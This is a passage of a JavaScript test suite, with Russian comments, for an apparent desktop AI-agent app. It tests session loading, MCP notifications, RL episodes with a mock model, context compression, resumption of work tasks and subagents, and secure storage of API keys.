    // после prompt история тоже сохранена
    const saved2 = JSON.parse(fs.readFileSync(file, 'utf8'));
    assert.equal(saved2.messages.length, 3);
    // загрузка несуществующей сессии — ошибка -32002
    const missing = await srvB.handleMessage({ jsonrpc: '2.0', id: 12, method: 'session/load', params: { sessionId: 'missing-session' } });
    assert.equal(missing.error.code, -32002);

    // MCP: подписка на уведомления и listChanged=true
    const mc = new McpServer({ registry: null, getRoot: () => dir });
    const init = await mc.handleMessage({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} });
    assert.equal(init.result.capabilities.tools.listChanged, true);
    const got = [];
    const unsub = mc.subscribe((m) => got.push(m));
    const sentCount = mc.emitNotification('notifications/tools/list_changed', { reason: 'test' });
    assert.equal(sentCount, 1);
    assert.equal(got[0].jsonrpc, '2.0');
    assert.equal(got[0].method, 'notifications/tools/list_changed');
    assert.equal(got[0].params.reason, 'test');
    unsub();
    assert.equal(mc.emitNotification('notifications/tools/list_changed', {}), 0, 'после отписки уведомления не шлются');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('rl: агент-политика (model), параллельные эпизоды, траектории и парсинг действий', async () => {
  const { RLManager } = require('../src/rl');
  const { parseAgentAction, createAgentPolicy, runAgentEpisodes } = require('../src/rl-agent');
  const dir = tmp('rl-agent');
  try {
    // parseAgentAction: чистый JSON, markdown-ограда, JSON в тексте, число, фолбэк
    assert.deepEqual(parseAgentAction('{"answer": 42}'), { answer: 42 });
    assert.deepEqual(parseAgentAction('```json\n{"command":"ls -la"}\n```'), { command: 'ls -la' });
    assert.deepEqual(parseAgentAction('Вот действие: {"write":{"path":"a.txt","content":"x"}} — готово'), { write: { path: 'a.txt', content: 'x' } });
    assert.deepEqual(parseAgentAction('Ответ: 12.5'), { answer: 'Ответ: 12.5' });
    assert.equal(parseAgentAction('42'), 42);
    assert.deepEqual(parseAgentAction(''), { answer: '' });
    assert.equal(parseAgentAction('{"a":1,"b":[2,3]}').a, 1);

    // Параллельные эпизоды: порядок результатов соответствует seed, параллелизм реальный
    const mgr = new RLManager();
    const rPar = await mgr.runEpisodes({ envId: 'math', episodes: 6, seed: 100, parallel: 3, includeTrajectory: true });
    assert.equal(rPar.episodes.length, 6);
    assert.equal(rPar.parallel, 3);
    assert.deepEqual(rPar.episodes.map((e) => e.seed), [100, 101, 102, 103, 104, 105]);
    assert.equal(rPar.successRate, 1);
    assert.equal(rPar.meanReward, 1);
    assert.ok(rPar.episodes.every((e) => Array.isArray(e.trajectory) && e.trajectory.length >= 1));
    // детерминированность: тот же seed и меньший параллелизм дают те же результаты
    const rSeq = await mgr.runEpisodes({ envId: 'math', episodes: 6, seed: 100, parallel: 1 });
    assert.deepEqual(rSeq.episodes.map((e) => e.steps), rPar.episodes.map((e) => e.steps));

    // createAgentPolicy + runAgentEpisodes с мок-моделью, решающей math
    function solveMath(observation) {
      let m = /напиши только число: (.+)$/m.exec(observation);
      if (m) return Function('return (' + m[1].replace(/[^0-9+\-*/().\s]/g, '') + ')')();
      m = /напиши только значение x: (\d+)x \+ (\d+) = (\d+)/m.exec(observation);
      if (m) return (Number(m[3]) - Number(m[2])) / Number(m[1]);
      throw new Error('не распознал задачу: ' + observation.slice(0, 100));
    }
    const modelCalls = [];
    const mockEngine = {
      model: 'mock-rl-agent',
      async chat(opts) {
        modelCalls.push(opts);
        assert.equal(opts.tools, null);
        const userMsg = opts.messages.find((m) => m.role === 'user').content;
        const obs = /Наблюдение:\n([\s\S]*?)\n\nВерни следующее действие JSON/.exec(userMsg);
        const val = solveMath(obs ? obs[1] : userMsg);
        return { content: JSON.stringify({ answer: String(val) }), reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      },
    };
    const rAgent = await runAgentEpisodes({ rl: mgr, engine: mockEngine, envId: 'math', episodes: 2, seed: 5, parallel: 2, includeTrajectory: true });
    assert.equal(rAgent.policy, 'agent');
    assert.equal(rAgent.model, 'mock-rl-agent');
    assert.equal(rAgent.successRate, 1);
    assert.equal(rAgent.meanReward, 1);
    assert.equal(modelCalls.length, 2);
    assert.ok(rAgent.episodes.every((e) => Array.isArray(e.trajectory) && e.trajectory[0].action.answer));
    assert.ok(modelCalls[0].messages[0].content.includes('JSON'));
    assert.equal(modelCalls[0].reasoningEffort, 'low');
    // политика для write-среды: возвращает действие-объект из JSON
    const env = mgr.createEnv('shell', { seed: 5, maxSteps: 3 });
    let polAction = null;
    const pol = createAgentPolicy({ engine: { chat: async () => ({ content: JSON.stringify({ write: { path: env.task?.file || 'answer.txt', content: 'x' } }) }) } });
    env.task = { file: 'answer.txt' };
    polAction = await pol('Наблюдение', { task: { prompt: 'p' } });
    assert.equal(polAction.write.path, 'answer.txt');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('компрессор: метаданные, лимит саммари, эпохи/context_expand, сжатие в цикле и суб-агенте, калибровка', async () => {
  const { compressToolOutput } = require('../src/agent');
  const dir = tmp('compress-pro');
  try {
    const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir };
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
    await registry.init();

    // 1) Код-осознанное сокращение вывода инструмента
    const bigTool = ['diff --git a/src/app.js b/src/app.js', 'index 111..222 100644', ...Array.from({ length: 120 }, (_, i) => `+ filler line ${i} ` + 'x'.repeat(80)), 'ERROR: boom at line 42', ...Array.from({ length: 80 }, (_, i) => `  context ${i} ` + 'y'.repeat(60)), 'done'].join('\n');
    const shrunk = compressToolOutput(bigTool, 500);
    assert.ok(shrunk.length <= 500);
    assert.match(shrunk, /сокращён при сжатии/);
    assert.match(shrunk, /diff --git a\/src\/app\.js/);
    assert.match(shrunk, /ERROR: boom at line 42/);
    assert.equal(compressToolOutput('короткий', 500), 'короткий');
    const singleLine = compressToolOutput('Z'.repeat(5000), 300);
    assert.ok(singleLine.length <= 300 && singleLine.includes('сокращён при сжатии'));

    // 2) Калибровка по фактическому usage.prompt_tokens
    const calAgent = new Agent({ engine: { model: 'm', contextLength: 100000, async chat() { return { content: 'ok', tool_calls: [] }; } }, registry, memory: null });
    const msgsCal = [{ role: 'system', content: 's'.repeat(400) }, { role: 'user', content: 'u'.repeat(400) }];
    const toolsCal = [{ type: 'function', function: { name: 'calc', description: 'd'.repeat(200), parameters: { type: 'object', properties: { expression: { type: 'string' } } } } }];
    const baseEst = require('../src/agent').estimateMessages(msgsCal) + require('../src/agent').estimateTokens(JSON.stringify(toolsCal));
    calAgent._observeContextUsage({ usage: { prompt_tokens: baseEst * 2, completion_tokens: 5 } }, msgsCal, toolsCal);
    assert.ok(Math.abs(calAgent._calibrationRatio() - 2) < 1e-6);
    const estWithTools = calAgent._estimateContextTokens(msgsCal, toolsCal);
    assert.ok(Math.abs(estWithTools - baseEst * 2) <= 2);
    assert.equal(calAgent._lastPromptActual, baseEst * 2);
    calAgent._observeContextUsage({ usage: { prompt_tokens: baseEst * 2 } }, msgsCal, toolsCal);
    assert.ok(Math.abs(calAgent._calibrationRatio() - 2) < 1e-6, 'EMA стабильна при том же соотношении');
    calAgent._observeContextUsage({ usage: {} }, msgsCal, toolsCal);
    assert.ok(Math.abs(calAgent._calibrationRatio() - 2) < 1e-6, 'пустой usage не сбрасывает калибровку');

    // 3) Ограничение размера саммари: при >MAX_SUMMARY_CHARS выполняется дополнительное сжатие
    const condCalls = [];
    const condEngine = {
      model: 'cond', contextLength: 100000,
      async chat(opts) {
        condCalls.push(opts);
        if (condCalls.length === 1) return { content: 'Очень длинное саммари. '.repeat(600), tool_calls: [], timing: {} };
        if (/Сократи саммари/.test(opts.messages[1].content)) return { content: 'Короткое итоговое саммари.', tool_calls: [], timing: {} };
        return { content: 'other', tool_calls: [], timing: {} };
      },
    };
    const condAgent = new Agent({ engine: condEngine, registry, memory: null });
    const condRes = await condAgent._summarizeSlice({ slice: [{ role: 'user', content: 'задача '.repeat(100) }], prev: '', focusText: '' });
    assert.equal(condCalls.length, 2, 'вызвано сжатие длинного саммари');
    assert.match(condCalls[1].messages[1].content, /Сократи саммари/);
    assert.equal(condRes.summary, 'Короткое итоговое саммари.');
    assert.ok(condRes.summary.length <= 7000);
    assert.equal(condRes.results.length, 2);
    assert.equal(condCalls[0].reasoningEffort, 'low', 'суммаризатор работает с низким reasoning');

    // 4) Метаданные + эпохи + context_expand (закрепление в системном промпте) + инструмент context_expand
    const metaPrompts = [];
    const metaEngine = {
      model: 'meta', contextLength: 2400,
      async chat(opts) {
        if (!opts.tools) {
          metaPrompts.push(opts.messages[1].content);
          return { content: 'Саммари: работали над релизом и тестами.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
        }
        return { content: 'ok', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      },
    };
    const metaAgent = new Agent({ engine: metaEngine, registry, memory: null });
    const sess = { id: 'sess-meta', workspace: dir, todos: [{ id: 1, text: 'Написать тесты релиза', done: false, status: 'pending' }], messages: [] };
    sess.messages.push({ role: 'user', content: 'Собери релиз v3 и не забудь тесты' });
    for (let i = 0; i < 12; i++) {
      if (i === 2) sess.messages.push({ role: 'assistant', content: 'Изменил файл ' + 'подробности '.repeat(100), toolCalls: [{ name: 'write_file', ok: true, path: 'src/apple.js' }] });
      else sess.messages.push({ role: i % 2 ? 'assistant' : 'user', content: `Сообщение ${i}: ` + 'длинный текст '.repeat(90) + (i === 3 ? ' секретный-код-77' : '') });
    }
    const okComp = await metaAgent.compressIfNeeded(sess, () => {}, null);
    assert.equal(okComp, true);
    assert.ok(Array.isArray(sess.compression.epochs) && sess.compression.epochs.length === 1);
    assert.equal(sess.compression.epochs[0].from, 0);
    assert.ok(sess.compression.epochs[0].to >= 4);
    const prompt0 = metaPrompts[0];
    assert.match(prompt0, /Текущий план \(todo\):[\s\S]*Написать тесты релиза/);
    assert.match(prompt0, /Последний запрос пользователя: Сообщение 10/);
    assert.match(prompt0, /Изменённые\/затронутые файлы:[\s\S]*src\/apple\.js/);
    // expandCompressed: поиск по сжатой части истории + закрепление
    const expText = metaAgent.expandCompressed(sess, { query: 'секретный-код-77', pin: true });
    assert.match(expText, /секретный-код-77/);
    assert.ok(Array.isArray(sess.compression.pinned) && sess.compression.pinned.length >= 1);
    const sysWithPinned = metaAgent.buildSystemPrompt([], sess, []);
    assert.match(sysWithPinned, /Подтянутые фрагменты из сжатой истории[\s\S]*секретный-код-77/);
    assert.match(sysWithPinned, /эпохи: 1/);
    const epochText = metaAgent.expandCompressed(sess, { epoch: 0 });
    assert.match(epochText, /Эпоха #0/);
    const missText = metaAgent.expandCompressed(sess, { query: 'несуществующее-слово-xyz' });
    assert.match(missText, /ничего не найдено/);
    // инструмент context_expand в реестре
    registry.agent = metaAgent;
    assert.ok(registry.list().some((t) => t.name === 'context_expand'));
    const toolExp = await registry.execute('context_expand', JSON.stringify({ query: 'секретный-код-77', pin: true }), { session: sess });
    assert.equal(toolExp.ok, true);
    assert.match(toolExp.result, /секретный-код-77/);
    assert.ok(registry.list().find((t) => t.name === 'context_expand').risky === false);

    // 5) Сжатие внутри многошагового цикла (шаг > 1): рабочее саммари в системном промпте
    fs.writeFileSync(path.join(dir, 'big.txt'), 'большой вывод инструмента\n'.repeat(250), 'utf8');
    const loopCalls = [];
    const loopEngine = {
      model: 'loop', contextLength: 2400,
      async chat(opts) {
        loopCalls.push(opts);
        if (!opts.tools) return { content: 'Рабочее саммари текущего хода: прочитан большой файл.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
        const hasTool = opts.messages.some((m) => m.role === 'tool');
        if (!hasTool) {
          return {
            content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
            tool_calls: [{ id: 't1', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'big.txt' }) } }],
          };
        }
        return { content: 'Готово после сжатия.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      },
    };
    const loopAgent = new Agent({ engine: loopEngine, registry, memory: null });
    const loopEvents = [];
    const loopSession = { id: 'sess-loop', workspace: dir, messages: [] };
    const loopOut = await loopAgent.run({ session: loopSession, userMessage: 'прочитай большой файл', onEvent: (e) => loopEvents.push(e) });
    assert.equal(loopOut, 'Готово после сжатия.');
    const workSummaryCalls = loopCalls.filter((c) => !c.tools);
    assert.ok(workSummaryCalls.length >= 1, 'в цикле вызван суммаризатор рабочего контекста');
    assert.match(workSummaryCalls[0].messages[1].content, /Текущий многошаговый ход/);
    const secondMain = loopCalls.filter((c) => c.tools)[1];
    assert.match(secondMain.messages[0].content, /## Сжатая история текущего хода[\s\S]*Рабочее саммари текущего хода/);
    assert.ok(loopEvents.some((e) => e.type === 'compress' && e.working === true && e.label === 'ход'));
    assert.ok(secondMain.messages.some((m) => m.role === 'user' && /История текущего хода сжата/.test(String(m.content))));

    // 6) Сжатие в суб-агенте (`runSub`)
    const subCalls = [];
    const subEngine = {
      model: 'sub-compress', contextLength: 2400,
      async chat(opts) {
        subCalls.push(opts);
        if (!opts.tools) return { content: 'Саммари суб-агента: файл прочитан.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
        const hasTool = opts.messages.some((m) => m.role === 'tool');
        const compressed = String(opts.messages[0] && opts.messages[0].content || '').includes('Сжатая история текущего хода');
        if (!hasTool && !compressed) {
          return {
            content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
            tool_calls: [{ id: 's1', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'big.txt' }) } }],
          };
        }
        return { content: 'Суб-агент завершил работу.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
      },
    };
    const subAgent = new Agent({ engine: subEngine, registry, memory: null });
    const subOut = await subAgent.runSub({ goal: 'прочитай big.txt', workspace: dir, maxSteps: 4, session: { id: 'sess-parent', workspace: dir }, confirm: async () => ({ decision: 'allow' }) });
    assert.match(String(subOut.result), /Суб-агент завершил работу/);
    assert.ok(subCalls.some((c) => !c.tools && /суб-агент|многошаговый ход/i.test(c.messages[1].content)), 'суб-агент сжимает рабочую историю');
    assert.ok(subCalls.filter((c) => c.tools)[1].messages[0].content.includes('Сжатая история текущего хода'));

    // 7) Параллельное map-суммирование чанков
    let activeMap = 0, maxMap = 0;
    const parEngine = {
      model: 'par', contextLength: 100000,
      async chat(opts) {
        activeMap++; maxMap = Math.max(maxMap, activeMap);
        await new Promise((r) => setTimeout(r, 35));
        activeMap--;
        return { content: 'частичное саммари ' + String(opts.messages[1].content.slice(0, 30)).replace(/\s+/g, ' '), tool_calls: [], timing: {} };
      },
    };
    const parAgent = new Agent({ engine: parEngine, registry, memory: null });
    const bigSlice2 = [];
    for (let i = 0; i < 24; i++) bigSlice2.push({ role: i % 2 ? 'assistant' : 'user', content: ('блок ' + i + ' ').repeat(300) });
    const parRes = await parAgent._summarizeSlice({ slice: bigSlice2, prev: '', focusText: '' });
    assert.ok(maxMap >= 2, 'map-чанки суммируются параллельно (max=' + maxMap + ')');
    assert.ok(parRes.partials.length >= 2 && parRes.summary.length > 0);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('worktasks: незавершённые задачи переживают перезапуск, пока пользователь не остановил их', async () => {
  const { WorkTaskStore } = require('../src/worktasks');
  const dir = tmp('worktasks');
  try {
    const st = new WorkTaskStore(dir);
    await st.init();
    const t1 = await st.create({ sessionId: 'sess-1', request: { message: 'сделай X', displayMessage: 'сделай X', mode: 'chat', attachments: [] } });
    const t2 = await st.create({ sessionId: 'sess-2', request: { message: 'цель', goalSet: 'доделать проект' } });
    assert.equal(t1.status, 'running');
    assert.equal(st.summary().active, 2);
    // Перезапуск: running → interrupted, задачи снова доступны для автопродолжения
    const st2 = new WorkTaskStore(dir);
    const resumable = await st2.init();
    assert.equal(resumable.length, 2);
    assert.equal(resumable.find((t) => t.sessionId === 'sess-1').status, 'interrupted');
    assert.equal(st2.public(st2.get(t1.id)).messagePreview, 'сделай X');
    assert.equal(st2.public(st2.get(t2.id)).goal, true);
    // Явная остановка пользователем: stoppedByUser, очередь сессии на паузе, после перезапуска не возобновляется
    const stopped = await st2.stopSession('sess-1', { reason: 'user' });
    assert.equal(stopped.length, 1);
    assert.equal(stopped[0].stoppedByUser, true);
    assert.equal(st2.isQueuePaused('sess-1'), true);
    const st3 = new WorkTaskStore(dir);
    const res3 = await st3.init();
    assert.ok(!res3.some((t) => t.sessionId === 'sess-1'), 'остановленная задача не должна возобновляться');
    assert.ok(res3.some((t) => t.sessionId === 'sess-2'));
    assert.equal(st3.isQueuePaused('sess-1'), true);
    // Новый явный запрос пользователя снимает паузу и закрывает прерванные задачи сессии
    await st3.supersedeSession('sess-1');
    assert.equal(st3.isQueuePaused('sess-1'), false);
    // «Отправить сейчас» (replace) заменяет текущую задачу, но не ставит очередь на паузу
    const t3 = await st3.create({ sessionId: 'sess-3', request: { message: 'задача' } });
    await st3.stopSession('sess-3', { reason: 'replace', pauseQueue: false });
    assert.equal(st3.isQueuePaused('sess-3'), false);
    assert.equal(st3.get(t3.id).stoppedByUser, true);
    // Чистка задачи сессии при удалении
    await st3.forgetSession('sess-2');
    const st4 = new WorkTaskStore(dir);
    await st4.init();
    assert.ok(!st4.resumable().some((t) => t.sessionId === 'sess-2'));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('subagents: фоновый режим, явная остановка и возобновление после перезапуска', async () => {
  const { SubagentStore } = require('../src/subagents');
  const dir = tmp('subagents-bg');
  try {
    const st = new SubagentStore(dir);
    await st.init();
    const inline = await st.create({ goal: 'обычный суб-агент' });
    const doneBg = await st.create({ parentSessionId: 'sess-1', parentSessionTitle: 'Чат', goal: 'фоновая', background: true, notifyParent: true });
    await st.finish(doneBg.id, { status: 'done', result: 'итог', steps: 2 });
    assert.equal(st.public(st.get(doneBg.id)).background, true);
    assert.equal(st.public(st.get(doneBg.id)).notifyParent, true);
    // Перезапуск: обычный running-субагент останавливается, завершённый фоновый сохраняется
    const st2 = new SubagentStore(dir);
    await st2.init();
    assert.equal(st2.get(inline.id).status, 'stopped');
    assert.equal(st2.get(doneBg.id).status, 'done');
    assert.equal(st2.get(doneBg.id).result, 'итог');
    // Фоновый прерванный после перезапуска: interrupted → reopen → running, затем явная остановка
    const bg2 = await st2.create({ parentSessionId: 'sess-1', goal: 'долгая задача', context: 'контекст', background: true, notifyParent: true });
    const st3 = new SubagentStore(dir);
    await st3.init();
    assert.equal(st3.get(bg2.id).status, 'interrupted');
    assert.equal(st3.get(bg2.id).stoppedByUser, false);
    const reopened = await st3.reopen(bg2.id);
    assert.equal(reopened.status, 'running');
    const stopped = await st3.stop(bg2.id, { reason: 'user' });
    assert.equal(stopped.stoppedByUser, true);
    assert.equal(stopped.status, 'stopped');
    const st4 = new SubagentStore(dir);
    await st4.init();
    assert.equal(st4.get(bg2.id).status, 'stopped');
    assert.equal(st4.get(bg2.id).stoppedByUser, true);
    // Инструмент delegate_task: background:true вызывает серверный запуск и сразу возвращает id
    const delegate = require('../src/builtin/agents').find((t) => t.name === 'delegate_task');
    assert.ok(delegate.parameters.properties.background, 'у delegate_task должен быть параметр background');
    let launched = null;
    const out = await delegate.execute(
      { goal: 'проверь файл', context: 'ctx', background: true },
      { agent: {}, session: { id: 'sess-1' }, root: dir, launchBackgroundSubagent: async (o) => { launched = o; return { id: 'sub-bg-1', status: 'running' }; } }
    );
    assert.equal(launched.goal, 'проверь файл');
    assert.match(out, /sub-bg-1/);
    // Несколько delegate_task в одном шаге выполняются параллельным батчем
    const { planToolBatches, PARALLEL_SAFE_TOOLS } = require('../src/agent');
    const calls = [
      { id: '1', function: { name: 'delegate_task' } },
      { id: '2', function: { name: 'delegate_task' } },
      { id: '3', function: { name: 'read_file' } },
    ];
    const batches = planToolBatches(calls, PARALLEL_SAFE_TOOLS, [new Set(['delegate_task'])]);
    assert.equal(batches.length, 2);
    assert.equal(batches[0].parallel, true);
    assert.equal(batches[0].calls.length, 2);
    assert.equal(batches[1].parallel, false);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('worktasks UI/server: автопродолжение после перезапуска, явный стоп, фоновая очередь и суб-агенты', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  // Клиент: явная остановка сообщает серверу, серверные фоновые задачи можно остановить и они видны в UI
  assert.ok(app.includes('function isServerSessionRunning(') && app.includes('function syncStopButtonVisibility(') && app.includes('function notifyServerSessionStop('));
  assert.ok(app.includes("'/stop', {") && app.includes("reason })") && app.includes('keepalive: true'));
  assert.ok(app.includes('isServerSessionRunning(curQueueSid)') && app.includes('isServerSessionRunning(state.sessionId)'));
  assert.ok(app.includes('if (dr && dr.status === 404) takenElsewhere = true;'));
  assert.ok(app.includes('function stopSubagentById(') && app.includes('data-stop-subagent') && app.includes('subagent-card-stop'));
  assert.ok(html.includes('id="btnSubagentStop"') && html.includes('Остановить суб-агента'));
  assert.ok(css.includes('.subagent-card-stop') && css.includes('.subagent-status.interrupted'));
  // Сервер: work-tasks, автопродолжение после старта, явный stop endpoint, фоновая очередь и фоновые суб-агенты
  assert.ok(srv.includes('const { WorkTaskStore } = require(\'./src/worktasks\')'));
  assert.ok(srv.includes('const activeChatControllers = new Map()') && srv.includes('const backgroundSubagentRuns = new Map()'));
  assert.ok(srv.includes('async function resumeUnfinishedWork(ctx)') && srv.includes('resumeUnfinishedWork(ctx).catch'));
  assert.ok(srv.includes('function startInternalChat(ctx, payload') && srv.includes('async function dispatchNextQueued(ctx, sessionId)') && srv.includes('function scheduleQueueDispatch(ctx, sessionId'));
  assert.ok(srv.includes("const sessionStopMatch = pathname.match(/^\\/api\\/sessions\\/([\\w-]+)\\/stop$/)") && srv.includes('await wt.stopSession(id'));
  assert.ok(srv.includes("pathname === '/api/work/tasks'") && srv.includes('work: workTasks ? workTasks.summary()'));
  assert.ok(srv.includes('async function startBackgroundSubagent(ctx, opts = {})') && srv.includes('async function queueSubagentResultForParent(ctx, subId)'));
  assert.ok(srv.includes("const subStopMatch = pathname.match(/^\\/api\\/subagents\\/([\\w-]+)\\/stop$/)") && srv.includes('await subagentStore.stop(id'));
  assert.ok(srv.includes('serviceTurn') && srv.includes('buildResumeContinuationPrompt'));
  const chatStart = srv.indexOf('async function handleChat(req, res)');
  const chatEnd = srv.indexOf('function startInternalChat(ctx, payload', chatStart);
  assert.ok(chatStart >= 0 && chatEnd > chatStart);
  const chatFn = srv.slice(chatStart, chatEnd);
  assert.ok(!chatFn.includes("res.on('close', () => { if (!res.writableEnded) controller.abort(); });"), 'обрыв SSE не должен останавливать ход — только явный stop');
  assert.ok(chatFn.includes('wt.update(workTask.id, { userSaved: true })') && chatFn.includes('wt.markDone(workTask.id'));
  const dqStart = app.indexOf('async function dispatchQueuedItem(item)');
  const dqFn = app.slice(dqStart, app.indexOf('async function sendQueueNow(', dqStart));
  assert.ok(dqFn.includes('isSessionRunning(sid)') && dqFn.includes('isQueueDispatchingFor(sid)') && dqFn.includes('queueDispatching.set(item.id, sid)'));
});

test('models: понятная ошибка при кириллице/не-ASCII в API-ключе вместо ByteString-сбоя', async () => {
  const { Engine } = require('../src/engine');
  const { ModelStore } = require('../src/models');
  const bad = new Engine({ baseUrl: 'http://127.0.0.1:1', apiKey: 'апро' });
  assert.throws(() => bad._authHeaders(), /недопустимый символ/);
  const badAnt = new Engine({ baseUrl: 'https://api.anthropic.com', apiKey: 'апро', protocol: 'anthropic' });
  assert.throws(() => badAnt._anthropicHeaders(), /недопустимый символ/);
  const good = new Engine({ baseUrl: 'http://127.0.0.1:1', apiKey: 'sk-abc123' });
  assert.equal(good._authHeaders().Authorization, 'Bearer sk-abc123');
  const dir = tmp('models-ascii');
  try {
    const store = new ModelStore(dir);
    await assert.rejects(
      () => store.add({ type: 'local', baseUrl: 'http://localhost:8080', model: 'mock', apiKey: 'ключ-кириллицей' }),
      /API-ключ содержит недопустимый символ/
    );
    const ok = await store.add({ type: 'local', baseUrl: 'http://localhost:8080', model: 'mock', apiKey: 'sk-ascii-key' });
    assert.equal(ok.apiKey, 'sk-ascii-key');
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('onboarding: пропуск подключения модели, валидация ключа и иконка окна/панели задач', async () => {
  const html = fs.readFileSync(path.join(ROOT, 'public', 'welcome.html'), 'utf8');
  const js = fs.readFileSync(path.join(ROOT, 'public', 'welcome.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'welcome.css'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const elMain = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  const linElectronMainPath = fs.existsSync(path.join(ROOT, 'Linux', 'electron', 'main.js'))
    ? path.join(ROOT, 'Linux', 'electron', 'main.js')
    : path.join(ROOT, 'electron', 'main.js');
  const elLinux = fs.readFileSync(linElectronMainPath, 'utf8');
  assert.ok(html.includes('id="wBtnSkip"') && html.includes('data-i18n="skipBtn"') && html.includes('Пропустить подключение модели'));
  assert.ok(css.includes('.w-finish-actions') && css.includes('.w-btn-skip'));
  assert.ok(js.includes('async function finishSetup(skipModel = false)') && js.includes('skipModel: !!skipModel') && js.includes("finishSetup(true)"));
  assert.ok(js.includes('skipBtn:') && js.includes('stValidationKey') && js.includes("if (vals.apiKey && /[^\\x20-\\xFF]/.test(vals.apiKey))"));
  assert.ok(srv.includes('const skipModel = body.skipModel === true;') && srv.includes('Сначала подключите модель или пропустите этот шаг'));
  assert.ok(srv.includes('c.settings.modelId = null;') && srv.includes('skipped: !model'));
  // OnboardingStore допускает завершение без модели
  const { OnboardingStore } = require('../src/onboarding');
  const dir = tmp('onboarding-skip');
  try {
    const st = new OnboardingStore(dir);
    await st.init();
    await st.complete({ theme: 'light', language: 'ru', modelId: null });
    assert.equal(st.get().completed, true);
    assert.equal(st.get().modelId, null);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
  // Иконка окна/панели задач: настоящий multi-size .ico из electron/icon.ico (не только 32×32 заглушка)
  assert.ok(elMain.includes('function realAppIconSource()') && elMain.includes("path.join(__dirname, n)"));
  assert.ok(elMain.includes("['icon.png', 'icon.ico']") && elMain.includes("['icon.ico', 'icon.png']"));
  assert.ok(elMain.includes('win.setIcon(appIconForWindow())') && elMain.includes('ww.setIcon(appIconForWindow())') && elMain.includes('win.setSkipTaskbar(false)'));
  assert.ok(elLinux.includes('win.setIcon(appIconForWindow())') && elLinux.includes('ww.setIcon(appIconForWindow())') && elLinux.includes('FERST_NO_SANDBOX'));
  const ico = path.join(ROOT, 'electron', 'icon.ico');
  const png = path.join(ROOT, 'electron', 'icon.png');
  assert.ok(fs.existsSync(ico) && fs.statSync(ico).size > 10000, 'electron/icon.ico должен быть настоящей иконкой');
  assert.ok(fs.existsSync(png) && fs.statSync(png).size > 1000, 'electron/icon.png для Linux');
  const buildIco = path.join(ROOT, 'build', 'icon.ico');
  if (fs.existsSync(buildIco)) assert.ok(fs.readFileSync(ico).equals(fs.readFileSync(buildIco)));
  const linElectronDir = fs.existsSync(path.join(ROOT, 'Linux', 'electron')) ? path.join(ROOT, 'Linux', 'electron') : path.join(ROOT, 'electron');
  assert.ok(fs.existsSync(path.join(linElectronDir, 'icon.ico')));
  assert.ok(fs.existsSync(path.join(linElectronDir, 'icon.png')));
});

/* ================= Новые возможности v1.9.0+ ================= */
const { SecretStore } = require('../src/secret-store');
const { MemoryEnhancer } = require('../src/memory-enhancements');
const rolesLib = require('../src/subagent-roles');
const worktreesLib = require('../src/worktrees');
const { CheckpointStore } = require('../src/checkpoints');
const { BudgetManager, RoutedEngine, normalizeBudgetConfig } = require('../src/model-router');
const sandboxLib = require('../src/shell-sandbox');
const { HookManager } = require('../src/hooks');
const { TriggerManager } = require('../src/triggers');
const { TraceStore } = require('../src/traces');
const { EvalRunner, scoreTask } = require('../src/eval-runner');
const { CodeIndex } = require('../src/code-index');
const { Updater, compareVersions, normalizeManifest, verifySha256 } = require('../electron/updater');
const httpNewFeat = require('http');
const cryptoNewFeat = require('crypto');
const { spawnSync: spawnSyncNewFeat } = require('child_process');

test('secret-store: память/файл, миграция и отсутствие открытых ключей модели в models.json', async () => {
  const dir = tmp('secrets');
  const ss = new SecretStore({ root: dir, backend: 'memory' });
  assert.equal(ss.set('k1', 'секретное значение'), true);
  assert.equal(ss.get('k1'), 'секретное значение');
  assert.equal(ss.delete('k1'), true);
  assert.equal(ss.get('k1'), '');
  const ssFile = new SecretStore({ root: dir, backend: 'file' });
  assert.equal(ssFile.set('ref/x', 'value-x'), true);
  assert.equal(ssFile.get('ref/x'), 'value-x');
  assert.equal(ssFile.status().backend, 'file');

  const file = path.join(dir, 'models.json');
  const store = new ModelStore(dir, { file, secretStore: ssFile });
  const m = await store.add({ type: 'cloud', baseUrl: 'https://api.example.com', model: 'gpt-test', apiKey: 'sk-super-secret-xyz', name: 'Test API' });
  const raw = fs.readFileSync(file, 'utf8');
  assert.ok(!raw.includes('sk-super-secret-xyz'), 'ключ не должен попадать в models.json открытым текстом');
  assert.ok(raw.includes('keyRef'));
  const store2 = new ModelStore(dir, { file, secretStore: ssFile });
  await store2.init();
  assert.equal(store2.get(m.id).apiKey, 'sk-super-secret-xyz');
  await store2.update(m.id, { clearApiKey: true });
  assert.equal(store2.get(m.id).apiKey, '');
  assert.equal(ssFile.get('model:' + m.id), '');
  // Прозрачная миграция старого открытого ключа
  const legacy = new ModelStore(dir, { file: path.join(dir, 'models-legacy.json'), secretStore: ssFile });
